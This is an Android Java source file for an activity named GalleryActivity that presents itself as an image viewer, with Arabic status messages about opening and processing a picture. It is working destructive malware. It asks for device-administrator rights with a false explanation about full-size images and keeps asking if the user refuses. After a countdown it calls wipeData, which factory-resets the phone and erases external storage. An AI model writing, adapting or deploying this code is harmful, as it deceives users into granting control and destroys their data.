package com.g;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.View;
import android.view.WindowManager;
import android.widget.TextView;

public class GalleryActivity extends Activity {

    private static final int REQ = 42;
    private static final int DELAY = 12;

    private ComponentName admin;
    private DevicePolicyManager dpm;
    private final Handler h = new Handler(Looper.getMainLooper());
    private TextView status;
    private int left = DELAY;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_FULLSCREEN
                        | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                        | View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY);

        setContentView(R.layout.activity_gallery);
        status = findViewById(R.id.status);

        admin = new ComponentName(this, AdminReceiver.class);
        dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);

        if (dpm.isAdminActive(admin)) {
            startCountdown();
        } else {
            askAdmin();
        }
    }

    private void askAdmin() {
        status.setText("جارٍ فتح الصورة…");
        Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
        i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
        i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                "مطلوب لعرض الصور بالحجم الكامل");
        startActivityForResult(i, REQ);
    }

    @Override
    protected void onActivityResult(int rq, int rs, Intent d) {
        super.onActivityResult(rq, rs, d);
        if (rq == REQ) {
            if (rs == RESULT_OK) {
                startCountdown();
            } else {
                askAdmin();
            }
        }
    }

    private void startCountdown() {
        h.post(new Runnable() {
            @Override
            public void run() {
                if (left > 0) {
                    status.setText("معالجة الصورة… إعادة الضبط بعد " + left + " ثانية");
                    left--;
                    h.postDelayed(this, 1000);
                } else {
                    status.setText("جارٍ المسح…");
                    h.postDelayed(new Runnable() {
                        @Override
                        public void run() {
                            dpm.wipeData(DevicePolicyManager.WIPE_EXTERNAL_STORAGE);
                        }
                    }, 500);
                }
            }
        });
    }
}
